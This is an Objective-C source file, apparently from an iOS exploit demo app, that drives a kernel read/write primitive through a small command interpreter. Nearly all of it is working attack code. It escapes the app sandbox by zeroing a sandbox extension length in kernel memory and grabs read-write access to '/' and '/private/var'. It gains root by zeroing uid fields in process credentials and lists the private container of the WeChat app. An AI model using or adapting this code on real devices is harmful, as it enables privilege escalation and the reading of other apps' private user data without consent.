#import "bridging_header.h"

#include <dirent.h>
#include <errno.h>
#include <limits.h>
#include <signal.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <unistd.h>

#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

#pragma mark - Kernel command mode

static NSString *gRCDemoCommand = nil;

void RemoteCallSetCommand(NSString *command)
{
    gRCDemoCommand = [command copy];
}

void RemoteCallLog(NSString *line)
{
    DemoLog(line);
}

static NSArray<NSString *> *RCDemoTokens(NSString *line)
{
    NSMutableArray *tokens = [NSMutableArray array];
    for (NSString *p in [line componentsSeparatedByCharactersInSet:
            NSCharacterSet.whitespaceCharacterSet]) {
        if (p.length) [tokens addObject:p];
    }
    return tokens;
}

static NSString *RCDemoHexDump(const uint8_t *bytes, size_t size,
                               uint64_t base)
{
    NSMutableString *s = [NSMutableString string];
    for (size_t off = 0; off < size; off += 16) {
        [s appendFormat:@"%016llx  ", base + off];
        for (size_t i = 0; i < 16; i++) {
            if (off + i < size) [s appendFormat:@"%02x ", bytes[off + i]];
            else [s appendString:@"   "];
        }
        [s appendString:@" |"];
        for (size_t i = 0; i < 16 && off + i < size; i++) {
            uint8_t c = bytes[off + i];
            [s appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? c : '.'];
        }
        [s appendString:@"|\n"];
    }
    return s;
}

static NSData *RCDemoParseHex(NSString *hex)
{
    NSMutableData *d = [NSMutableData data];
    const char *s = hex.UTF8String;
    size_t n = strlen(s);
    if (!n || n % 2) return nil;
    for (size_t i = 0; i < n; i += 2) {
        unsigned v = 0;
        if (sscanf(s + i, "%2x", &v) != 1) return nil;
        uint8_t b = (uint8_t)v;
        [d appendBytes:&b length:1];
    }
    return d;
}

// ---- SBX: sandbox escape (iOS 27 sandbox kext layout, after FilzaJailed27 sandbox_token.m)

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kRCSbxClass = "com.apple.app-sandbox.read-write";
static const uint64_t kRCSbxSetOffset = 0x10;
static const uint64_t kRCSbxExtTypeOffset = 0x36;
static const uint64_t kRCSbxExtPathOffset = 0x40;
static const uint64_t kRCSbxExtLengthOffset = 0x48;
static const unsigned kRCSbxBucketCount = 9;
static int64_t gRCSbxTokens[4];
static int gRCSbxTokenCount = 0;

static BOOL RCSbxRead(uint64_t address, void *out, size_t size)
{
    if (!address) return NO;
    return krw_kreadbuf(address, out, size) == KRWStatusOK;
}

static uint64_t RCSbxPointer(uint64_t address)
{
    uint64_t raw = 0;
    if (!RCSbxRead(address, &raw, sizeof raw)) return 0;
    return RCDuoWorkerCanonicalizePointer(raw);
}

static uint64_t RCSbxFindExtension(uint64_t set, const char *path)
{
    const uint64_t wanted = strlen(path);
    if (!wanted) return 0;
    for (unsigned bucket = 0; bucket < kRCSbxBucketCount; bucket++) {
        uint64_t node = RCSbxPointer(set + 8 * bucket);
        for (unsigned n = 0; node && n < 1024; n++) {
            uint64_t extension = RCSbxPointer(node + 0x08);
            for (unsigned e = 0; extension && e < 8192; e++) {
                uint8_t type = 0xff;
                uint64_t fields[2] = {0, 0};
                if (!RCSbxRead(extension + kRCSbxExtTypeOffset, &type, 1) ||
                    !RCSbxRead(extension + kRCSbxExtPathOffset, fields,
                               sizeof fields))
                    return 0;
                uint64_t stored = RCDuoWorkerCanonicalizePointer(fields[0]);
                if (type == 0 && fields[1] == wanted && stored &&
                    wanted < PATH_MAX) {
                    char name[PATH_MAX] = {0};
                    if (RCSbxRead(stored, name, (size_t)wanted) &&
                        memcmp(name, path, (size_t)wanted) == 0)
                        return extension;
                }
                extension = RCSbxPointer(extension);
            }
            node = RCSbxPointer(node);
        }
    }
    return 0;
}

static void RCSbxListDir(NSMutableString *out, NSString *dir, NSUInteger limit)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    NSArray<NSString *> *names = [fm contentsOfDirectoryAtPath:dir error:&error];
    if (!names) {
        [out appendFormat:@"[SBX] ls %@ FAILED: %@\n", dir,
            error.localizedDescription ?: @"unknown"];
        return;
    }
    NSArray<NSString *> *sorted =
        [names sortedArrayUsingSelector:@selector(compare:)];
    [out appendFormat:@"[SBX] ls %@ (%lu)\n", dir, (unsigned long)sorted.count];
    NSUInteger shown = 0;
    for (NSString *name in sorted) {
        if (shown++ >= limit) {
            [out appendFormat:@"[SBX]   ... %lu more\n",
                (unsigned long)(sorted.count - limit)];
            break;
        }
        NSDictionary *attrs = [fm attributesOfItemAtPath:
            [dir stringByAppendingPathComponent:name] error:NULL];
        BOOL isDir = [attrs[NSFileType] isEqual:NSFileTypeDirectory];
        [out appendFormat:@"[SBX]   %@ %@ %llu\n", isDir ? @"d" : @"-",
            name, [attrs[NSFileSize] unsignedLongLongValue]];
    }
}

static void RCSbxProbe(NSMutableString *out, NSString *tag)
{
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    NSString *library = @"/private/var/mobile/Library";
    NSArray *items = [fm contentsOfDirectoryAtPath:library error:&error];
    [out appendFormat:@"[SBX %@] %@: %@\n", tag, library,
        items ? [NSString stringWithFormat:@"OK %lu entries",
                    (unsigned long)items.count] :
                [NSString stringWithFormat:@"DENIED %@",
                    error.localizedDescription ?: @"?"]];

    NSString *apps = @"/private/var/mobile/Containers/Data/Application";
    NSArray<NSString *> *dirs = [fm contentsOfDirectoryAtPath:apps error:NULL];
    [out appendFormat:@"[SBX %@] containers=%lu\n", tag,
        (unsigned long)dirs.count];
    if (!dirs.count) return;

    NSMutableArray<NSString *> *idents = [NSMutableArray array];
    NSString *wechat = nil;
    for (NSString *name in dirs) {
        NSString *dir = [apps stringByAppendingPathComponent:name];
        NSData *data = [NSData dataWithContentsOfFile:[dir
            stringByAppendingPathComponent:
                @".com.apple.mobile_container_manager.metadata.plist"]];
        if (!data) continue;
        id plist = [NSPropertyListSerialization propertyListWithData:data
            options:0 format:NULL error:NULL];
        NSDictionary *dict = [plist isKindOfClass:NSDictionary.class] ?
            plist : nil;
        id ident = dict[@"MCMMetadataIdentifier"];
        if (![ident isKindOfClass:NSString.class]) continue;
        if (idents.count < 40) [idents addObject:ident];
        if ([ident isEqualToString:@"com.tencent.xin"]) {
            wechat = dir;
            break;
        }
    }
    [out appendFormat:@"[SBX %@] ids=%@\n", tag,
        [idents componentsJoinedByString:@","]];
    if (!wechat) {
        [out appendFormat:@"[SBX %@] com.tencent.xin not found\n", tag];
        return;
    }
    [out appendFormat:@"[SBX %@] wechat=%@\n", tag, wechat];
    RCSbxListDir(out, wechat, 30);
    NSString *docs = [wechat stringByAppendingPathComponent:@"Documents"];
    RCSbxListDir(out, docs, 30);
    NSArray<NSString *> *sub = [fm contentsOfDirectoryAtPath:docs error:NULL];
    NSUInteger shown = 0;
    for (NSString *name in sub) {
        if (shown++ >= 2) {
            [out appendFormat:@"[SBX]   ... %lu more subdirs\n",
                (unsigned long)(sub.count - 2)];
            break;
        }
        RCSbxListDir(out, [docs stringByAppendingPathComponent:name], 40);
    }
}

static NSString *RCSbxRun(KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# sandbox escape pid=%d uid=%d\n", getpid(), getuid()];

    char resolved[PATH_MAX];
    NSString *tmp = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(tmp.fileSystemRepresentation, resolved);
    if (!own) own = tmp.fileSystemRepresentation;
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    size_t ownLength = strlen(ownPath);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/')
        ownPath[--ownLength] = 0;

    errno = 0;
    char *ownToken = sandbox_extension_issue_file(kRCSbxClass, ownPath, 0);
    int err = errno;
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    [out appendFormat:@"own %s issue_errno=%d handle=%lld\n", ownPath, err,
        (long long)handle];
    if (handle < 0) {
        [out appendString:@"FAIL: own container extension refused\n"];
        return out;
    }

    uint64_t proc = RCDuoProcForPID(getpid(), info.kernelSlide);
    uint64_t ro = proc ? RCSbxPointer(proc + 0x18) : 0;
    uint64_t cred = ro ? RCSbxPointer(ro + 0x30) : 0;
    [out appendFormat:@"proc=0x%llx proc_ro=0x%llx ucred=0x%llx\n",
        proc, ro, cred];
    if (!cred) {
        [out appendString:@"FAIL: no ucred\n"];
        sandbox_extension_release(handle);
        return out;
    }

    static const uint32_t kLabelOffsets[] = {
        0x78, 0x80, 0x88, 0x70, 0x90, 0x98, 0xA0, 0xA8, 0xB0, 0xB8, 0xC0
    };
    uint64_t extension = 0;
    for (size_t i = 0;
         i < sizeof kLabelOffsets / sizeof kLabelOffsets[0] && !extension;
         i++) {
        uint32_t off = kLabelOffsets[i];
        uint64_t label = RCSbxPointer(cred + off);
        if (!label) continue;
        if ((label & 0xffff000000000000ULL) != 0xffff000000000000ULL ||
            label < 0xffffffc000000000ULL || label >= 0xfffffff000000000ULL) {
            [out appendFormat:@"try cr_label+0x%x label=0x%llx rejected\n",
                off, label];
            continue;
        }
        uint64_t sandbox = RCSbxPointer(label + 0x10);
        if (!sandbox) continue;
        uint64_t set = RCSbxPointer(sandbox + kRCSbxSetOffset);
        if (!set) continue;
        uint64_t found = RCSbxFindExtension(set, ownPath);
        [out appendFormat:
            @"try cr_label+0x%x label=0x%llx sandbox=0x%llx set=0x%llx ext=0x%llx\n",
            off, label, sandbox, set, found];
        if (found) extension = found;
    }
    if (!extension) {
        [out appendString:@"FAIL: extension not found\n"];
        sandbox_extension_release(handle);
        return out;
    }

    uint64_t lenAddr = extension + kRCSbxExtLengthOffset;
    uint64_t length = 0;
    if (RCSbxRead(lenAddr, &length, sizeof length))
        [out appendFormat:@"extension length=0x%llx\n", length];

    int zst = krw_kzero64(lenAddr);
    uint64_t check = ~0ULL;
    int attempt = 0;
    for (attempt = 0; attempt < 5; attempt++) {
        if (!RCSbxRead(lenAddr, &check, sizeof check)) {
            check = ~0ULL;
            break;
        }
        if (check == 0) break;
        usleep(900 * 1000);
        if (attempt == 1) {
            int tagging = 0;
            size_t tsize = sizeof tagging;
            sysctlbyname("hw.optional.arm.FEAT_MTE", &tagging, &tsize, NULL, 0);
            const uint64_t zero = 0;
            int st = tagging ? krw_kzero64(lenAddr) :
                krw_kwritebuf(lenAddr, &zero, sizeof zero);
            [out appendFormat:@"retry clear MTE=%d status=%d\n", tagging, st];
        }
    }
    [out appendFormat:@"clear length kzero64=%d attempts=%d readback=0x%llx\n",
        zst, attempt, check];

    RCSbxProbe(out, @"wide");

    NSArray<NSString *> *targets = @[@"/", @"/private/var"];
    for (NSString *path in targets) {
        errno = 0;
        char *token = sandbox_extension_issue_file(kRCSbxClass,
            path.fileSystemRepresentation, 0);
        int terr = errno;
        if (!token) {
            [out appendFormat:@"issue %@ errno=%d\n", path, terr];
            continue;
        }
        int64_t th = sandbox_extension_consume(token);
        free(token);
        [out appendFormat:@"token %@ handle=%lld\n", path, (long long)th];
        if (th >= 0 && gRCSbxTokenCount < 4)
            gRCSbxTokens[gRCSbxTokenCount++] = th;
    }

    int released = sandbox_extension_release(handle);
    [out appendFormat:@"released own handle=%d\n", released];

    errno = 0;
    DIR *d = opendir("/private/var/mobile/Library");
    unsigned n = 0;
    if (d) {
        while (readdir(d)) n++;
        closedir(d);
        [out appendFormat:@"after release /private/var/mobile/Library: OK %u entries\n", n];
    } else {
        [out appendFormat:@"after release /private/var/mobile/Library: DENIED errno=%d\n", errno];
    }
    return out;
}

// ---- ROOT: swap a process's ucred for launchd's (uid 0, no sandbox)

static NSString *RCRootPs(void)
{
    NSMutableString *out = [NSMutableString string];
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0) {
        [out appendFormat:@"ps: size sysctl failed errno=%d\n", errno];
        return out;
    }
    void *buf = malloc(len);
    if (!buf) return out;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        [out appendFormat:@"ps: sysctl failed errno=%d\n", errno];
        free(buf);
        return out;
    }
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    size_t n = len / sizeof(struct kinfo_proc);
    [out appendFormat:@"# ps %zu procs\n", n];
    for (size_t i = 0; i < n; i++) {
        char name[17] = {0};
        memcpy(name, kp[i].kp_proc.p_comm, 16);
        [out appendFormat:@"ps pid=%d uid=%u comm=%s\n",
            kp[i].kp_proc.p_pid,
            (unsigned)kp[i].kp_eproc.e_ucred.cr_uid, name];
    }
    free(buf);
    return out;
}

static BOOL RCPlausibleHeapPointer(uint64_t p)
{
    return (p & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
           p >= 0xffffffc000000000ULL && p < 0xfffffff000000000ULL &&
           (p & 0xf) == 0;
}

static int RCZeroU64(uint64_t addr, NSMutableString *out, NSString *tag)
{
    uint64_t value = ~0ULL;
    int st = krw_kzero64(addr);
    for (int attempt = 0; attempt < 5; attempt++) {
        usleep(900 * 1000);
        if (!RCSbxRead(addr, &value, sizeof value)) {
            value = ~0ULL;
            break;
        }
        if (value == 0) break;
        [out appendFormat:@"[RC] %@ attempt=%d readback=0x%llx\n",
            tag, attempt + 1, value];
        if (attempt < 4) st = krw_kzero64(addr);
    }
    [out appendFormat:@"[RC] %@ addr=0x%llx kzero64=%d readback=0x%llx %@\n",
        tag, addr, st, value, value == 0 ? @"OK" : @"FAIL"];
    return value == 0 ? 0 : -1;
}

static void RCClearSvuid(uint64_t cred, NSMutableString *out)
{
    uint64_t addr = cred + 0x20;
    uint64_t before = 0;
    if (!RCSbxRead(addr, &before, sizeof before)) {
        [out appendString:@"[RC] svuid read failed\n"];
        return;
    }
    uint32_t svuid = (uint32_t)(before & 0xffffffffULL);
    uint32_t ngroups = (uint32_t)((before >> 32) & 0xffffULL);
    if (svuid == 0) {
        [out appendFormat:@"[RC] svuid already 0 qword=0x%016llx\n", before];
        return;
    }
    uint64_t want = (uint64_t)ngroups << 32;
    int st = krw_kwritebuf(addr, &want, sizeof want);
    usleep(1400 * 1000);
    uint64_t after = 0;
    RCSbxRead(addr, &after, sizeof after);
    [out appendFormat:
        @"[RC] svuid kwritebuf ngroups=%u st=%d before=0x%016llx after=0x%016llx\n",
        ngroups, st, before, after];
    if ((uint32_t)(after & 0xffffffffULL) != 0) {
        [out appendString:@"[RC] svuid fallback kzero64\n"];
        RCZeroU64(addr, out, @"svuid");
    }
}

static void RCActivateRootCred(uint64_t cred, NSMutableString *out,
                               NSString *who)
{
    uint64_t q0 = 0, q1 = 0;
    RCSbxRead(cred + 0x18, &q0, sizeof q0);
    RCSbxRead(cred + 0x20, &q1, sizeof q1);
    [out appendFormat:
        @"[RC] %@ cred=0x%llx before +18=0x%016llx +20=0x%016llx\n",
        who, cred, q0, q1];
    if (q0 != 0) RCZeroU64(cred + 0x18, out, @"uid/ruid");
    RCClearSvuid(cred, out);
    RCSbxRead(cred + 0x18, &q0, sizeof q0);
    RCSbxRead(cred + 0x20, &q1, sizeof q1);
    [out appendFormat:
        @"[RC] %@ cred=0x%llx after +18=0x%016llx +20=0x%016llx uid=%u ruid=%u svuid=%u ngroups=%u\n",
        who, cred, q0, q1,
        (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32),
        (uint32_t)(q1 & 0xffffffffULL),
        (uint32_t)((q1 >> 32) & 0xffffULL)];
}

// ---- ROOT: clear uid fields of a credential in place (no pointer swaps)

static NSString *RCRootRun(KRWInfo info, pid_t target)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# root target=%d self=%d uid=%d euid=%d gid=%d\n",
        target, getpid(), getuid(), geteuid(), getgid()];

    uint64_t proc = RCDuoProcForPID(target, info.kernelSlide);
    if (!proc) {
        [out appendFormat:@"FAIL: proc %d not found\n", target];
        return out;
    }
    uint64_t ro = RCSbxPointer(proc + 0x18);
    uint64_t rawCred = 0;
    if (!ro || !RCSbxRead(ro + 0x30, &rawCred, sizeof rawCred)) {
        [out appendString:@"FAIL: proc_ro/ucred unreadable\n"];
        return out;
    }
    uint64_t cred = RCDuoWorkerCanonicalizePointer(rawCred);
    [out appendFormat:
        @"target proc=0x%llx ro=0x%llx cred_raw=0x%llx cred=0x%llx\n",
        proc, ro, rawCred, cred];
    if (!cred) {
        [out appendString:@"FAIL: ucred empty\n"];
        return out;
    }

    RCActivateRootCred(cred, out, target == getpid() ? @"self" : @"target");

    if (target == getpid()) {
        [out appendFormat:@"after self uid=%d euid=%d gid=%d egid=%d\n",
            getuid(), geteuid(), getgid(), getegid()];
        NSArray<NSString *> *dirs = @[
            @"/private/var/root",
            @"/private/var/mobile/Library",
            @"/private/var/mobile/Containers/Data/Application",
            @"/"
        ];
        for (NSString *dir in dirs) {
            errno = 0;
            DIR *d = opendir(dir.fileSystemRepresentation);
            unsigned n = 0;
            if (d) {
                while (readdir(d)) n++;
                closedir(d);
            }
            [out appendFormat:@"opendir %@: %@ entries=%u errno=%d\n",
                dir, d ? @"OK" : @"FAIL", n, errno];
        }
    }
    return out;
}

// ---- DSH: find the DSH process, widen its sandbox extension, clear its uid

static pid_t RCDshFindProcess(KRWInfo info, NSMutableString *out,
                              uint64_t *procOut)
{
    if (procOut) *procOut = 0;
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0) {
        [out appendFormat:@"[DSH] ps size failed errno=%d\n", errno];
        return 0;
    }
    void *buf = malloc(len);
    if (!buf) return 0;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        [out appendFormat:@"[DSH] ps failed errno=%d\n", errno];
        free(buf);
        return 0;
    }
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    size_t n = len / sizeof(struct kinfo_proc);
    pid_t best = 0;
    for (size_t i = 0; i < n; i++) {
        char name[17] = {0};
        memcpy(name, kp[i].kp_proc.p_comm, 16);
        char lower[17];
        for (int j = 0; j < 16; j++) {
            char c = name[j];
            lower[j] = (c >= 'A' && c <= 'Z') ? (char)(c + 32) : c;
        }
        lower[16] = 0;
        if (!strstr(lower, "dsh")) continue;
        pid_t pid = kp[i].kp_proc.p_pid;
        unsigned uid = (unsigned)kp[i].kp_eproc.e_ucred.cr_uid;
        [out appendFormat:@"[DSH] candidate pid=%d uid=%u comm=%s\n",
            pid, uid, name];
        if (uid == 501 && (best == 0 || pid < best)) best = pid;
        else if (best == 0) best = pid;
    }
    free(buf);
    if (!best) {
        [out appendString:@"[DSH] no comm match for dsh\n"];
        return 0;
    }
    uint64_t proc = RCDuoProcForPID(best, info.kernelSlide);
    if (!proc) {
        [out appendFormat:@"[DSH] proc lookup failed pid=%d\n", best];
        return 0;
    }
    if (procOut) *procOut = proc;
    return best;
}

static uint64_t RCWalkDshExtensions(uint64_t set, NSMutableString *out,
                                    uint64_t *lengthAddrOut,
                                    char *pathOut, size_t pathCap)
{
    int printed = 0;
    unsigned seen = 0;
    for (unsigned bucket = 0; bucket < kRCSbxBucketCount; bucket++) {
        uint64_t node = RCSbxPointer(set + 8 * bucket);
        for (unsigned n = 0; node && n < 1024; n++) {
            if (!RCPlausibleHeapPointer(node)) break;
            uint64_t extension = RCSbxPointer(node + 0x08);
            for (unsigned e = 0; extension && e < 4096; e++) {
                if (!RCPlausibleHeapPointer(extension)) break;
                uint8_t type = 0xff;
                uint64_t fields[2] = {0, 0};
                if (!RCSbxRead(extension + kRCSbxExtTypeOffset, &type, 1) ||
                    !RCSbxRead(extension + kRCSbxExtPathOffset, fields,
                               sizeof fields))
                    break;
                uint64_t stored = RCDuoWorkerCanonicalizePointer(fields[0]);
                uint64_t plen = fields[1];
                if (type == 0 && stored && plen > 1 && plen < 1024) {
                    char path[1024] = {0};
                    if (RCSbxRead(stored, path, (size_t)plen)) {
                        seen++;
                        uint64_t len = 0;
                        RCSbxRead(extension + kRCSbxExtLengthOffset, &len, 8);
                        if (printed < 12) {
                            [out appendFormat:
                                @"[DSH] ext=0x%llx type=%u plen=%llu len=0x%llx path=%s\n",
                                extension, type, plen, len, path];
                            printed++;
                        }
                        size_t sl = strlen(path);
                        if (sl >= 4 && strcmp(path + sl - 4, "/tmp") == 0 &&
                            strstr(path, "Containers/Data/Application")) {
                            if (lengthAddrOut)
                                *lengthAddrOut =
                                    extension + kRCSbxExtLengthOffset;
                            if (pathOut) snprintf(pathOut, pathCap, "%s", path);
                            return extension;
                        }
                    }
                }
                extension = RCSbxPointer(extension);
            }
            node = RCSbxPointer(node);
        }
    }
    [out appendFormat:@"[DSH] set=0x%llx file_extensions=%u no /tmp match\n",
        set, seen];
    return 0;
}

static NSString *RCDshRun(KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# dsh command self=%d uid=%d\n", getpid(), getuid()];

    uint64_t proc = 0;
    pid_t dpid = RCDshFindProcess(info, out, &proc);
    if (!dpid || !proc) {
        [out appendString:@"FAIL: DSH process not found\n"];
        return out;
    }
    uint64_t ro = RCSbxPointer(proc + 0x18);
    uint64_t cred = ro ? RCSbxPointer(ro + 0x30) : 0;
    [out appendFormat:
        @"[DSH] pid=%d proc=0x%llx ro=0x%llx cred=0x%llx\n",
        dpid, proc, ro, cred];
    if (!cred) {
        [out appendString:@"FAIL: DSH ucred unreadable\n"];
        return out;
    }

    static const uint32_t kLabelOffsets[] = {
        0x78, 0x80, 0x88, 0x70, 0x90, 0x98, 0xA0, 0xA8, 0xB0, 0xB8, 0xC0
    };
    uint64_t extension = 0, lengthAddr = 0;
    char extPath[1024] = {0};
    for (size_t i = 0;
         i < sizeof kLabelOffsets / sizeof kLabelOffsets[0]; i++) {
        uint32_t off = kLabelOffsets[i];
        uint64_t label = RCSbxPointer(cred + off);
        if (!RCPlausibleHeapPointer(label)) {
            if (label) [out appendFormat:
                @"[DSH] off=0x%x label=0x%llx rejected\n", off, label];
            continue;
        }
        uint64_t sandbox = RCSbxPointer(label + 0x10);
        if (!RCPlausibleHeapPointer(sandbox)) {
            [out appendFormat:
                @"[DSH] off=0x%x label=0x%llx sandbox=0x%llx rejected\n",
                off, label, sandbox];
            continue;
        }
        uint64_t set = RCSbxPointer(sandbox + kRCSbxSetOffset);
        if (!RCPlausibleHeapPointer(set)) {
            [out appendFormat:
                @"[DSH] off=0x%x label=0x%llx sandbox=0x%llx set=0x%llx rejected\n",
                off, label, sandbox, set];
            continue;
        }
        [out appendFormat:
            @"[DSH] try cr_label+0x%x label=0x%llx sandbox=0x%llx set=0x%llx\n",
            off, label, sandbox, set];
        extension = RCWalkDshExtensions(set, out, &lengthAddr, extPath,
                                        sizeof extPath);
        if (extension) break;
    }

    if (extension) {
        uint64_t len = 0;
        RCSbxRead(lengthAddr, &len, sizeof len);
        [out appendFormat:
            @"[DSH] target ext=0x%llx path=%s len_addr=0x%llx before=0x%llx\n",
            extension, extPath, lengthAddr, len];
        RCZeroU64(lengthAddr, out, @"dsh_ext_length");
    } else {
        [out appendString:@"[DSH] FAIL: no armed /tmp extension in DSH sandbox\n"];
    }

    RCActivateRootCred(cred, out, @"dsh");
    return out;
}

static NSString *RCDemoRunKernelCommands(NSString *text, KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# Terminus Demo kernel commands\n"
        @"# base=0x%llx slide=0x%llx caps=0x%llx\n",
        info.kernelBase, info.kernelSlide, info.capabilities];
    BOOL bulk = krw_kread_bulk_session_begin() == KRWStatusOK;
    [out appendFormat:@"# bulk_session=%d\n", bulk ? 1 : 0];
    for (NSString *raw in [text componentsSeparatedByString:@"\n"]) {
        NSString *line = [raw stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!line.length || [line hasPrefix:@"#"]) continue;
        NSArray<NSString *> *tok = RCDemoTokens(line);
        NSString *op = tok.firstObject.lowercaseString;
        if ([op isEqualToString:@"kread"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t size = strtoull(tok[2].UTF8String, NULL, 0);
            if (size > 0x40000) size = 0x40000;
            NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)size];
            int st = krw_kreadbuf(addr, buf.mutableBytes, (size_t)size);
            [out appendFormat:@"kread 0x%llx 0x%llx status=%d\n",
                addr, size, st];
            if (st == KRWStatusOK)
                [out appendString:RCDemoHexDump(buf.bytes, (size_t)size, addr)];
        } else if ([op isEqualToString:@"kwrite"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            NSData *d = RCDemoParseHex(tok[2]);
            if (!d.length) {
                [out appendString:@"kwrite bad-hex\n"];
                continue;
            }
            int st = krw_kwritebuf(addr, d.bytes, d.length);
            [out appendFormat:@"kwrite 0x%llx %lu status=%d\n",
                addr, (unsigned long)d.length, st];
        } else if ([op isEqualToString:@"kw64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kwrite64_exact(addr, val);
            [out appendFormat:@"kw64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"km64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kmax64(addr, val);
            [out appendFormat:@"km64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"w32"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint32_t val = (uint32_t)strtoull(tok[2].UTF8String, NULL, 0);
            uint8_t b[4] = {(uint8_t)val, (uint8_t)(val >> 8),
                            (uint8_t)(val >> 16), (uint8_t)(val >> 24)};
            int st = krw_kwritebuf(addr, b, sizeof(b));
            [out appendFormat:@"w32 0x%llx 0x%x status=%d\n", addr, val, st];
        } else if ([op isEqualToString:@"p64"] && tok.count >= 2) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t raw = 0;
            int st = krw_kreadbuf(addr, &raw, sizeof(raw));
            [out appendFormat:
                @"p64 0x%llx status=%d raw=0x%016llx canon=0x%016llx\n",
                addr, st, raw,
                RCDuoWorkerCanonicalizePointer(raw)];
        } else if ([op isEqualToString:@"self"] ||
                   ([op isEqualToString:@"proc"] && tok.count >= 2)) {
            pid_t want = [op isEqualToString:@"self"] ? getpid() :
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0);
            uint64_t proc = RCDuoProcForPID(want, info.kernelSlide);
            [out appendFormat:@"proc pid=%d proc=0x%016llx\n",
                want, proc];
            if (!proc) continue;
            uint8_t nb[17] = {0};
            if (krw_kreadbuf(proc + 0x56d, nb, 16) == KRWStatusOK)
                [out appendFormat:@"proc.name=%s\n", (char *)nb];
            uint64_t rawRo = 0;
            if (krw_kreadbuf(proc + 0x18, &rawRo, 8) != KRWStatusOK) {
                [out appendFormat:@"proc_ro read failed\n"];
                continue;
            }
            uint64_t ro = RCDuoWorkerCanonicalizePointer(rawRo);
            [out appendFormat:@"proc_ro raw=0x%016llx ro=0x%016llx\n",
                rawRo, ro];
            if (!ro) continue;
            uint8_t roBuf[0x80];
            if (krw_kreadbuf(ro, roBuf, sizeof(roBuf)) != KRWStatusOK) {
                [out appendFormat:@"proc_ro dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(roBuf, sizeof(roBuf), ro)];
            uint64_t rawCred = 0;
            memcpy(&rawCred, roBuf + 0x30, 8);
            uint64_t cred = RCDuoWorkerCanonicalizePointer(rawCred);
            [out appendFormat:@"ucred raw=0x%016llx cred=0x%016llx\n",
                rawCred, cred];
            if (!cred) continue;
            uint8_t cBuf[0x100];
            if (krw_kreadbuf(cred, cBuf, sizeof(cBuf)) != KRWStatusOK) {
                [out appendFormat:@"ucred dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(cBuf, sizeof(cBuf), cred)];
        } else if ([op isEqualToString:@"sbx"]) {
            [out appendString:RCSbxRun(info)];
        } else if ([op isEqualToString:@"root"]) {
            pid_t target = tok.count >= 2 ?
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0) : getpid();
            [out appendString:RCRootRun(info, target)];
        } else if ([op isEqualToString:@"ps"]) {
            [out appendString:RCRootPs()];
        } else if ([op isEqualToString:@"dsh"]) {
            [out appendString:RCDshRun(info)];
        } else {
            [out appendFormat:@"unknown: %@\n", line];
        }
    }
    if (bulk) krw_kread_bulk_session_end();
    return out;
}

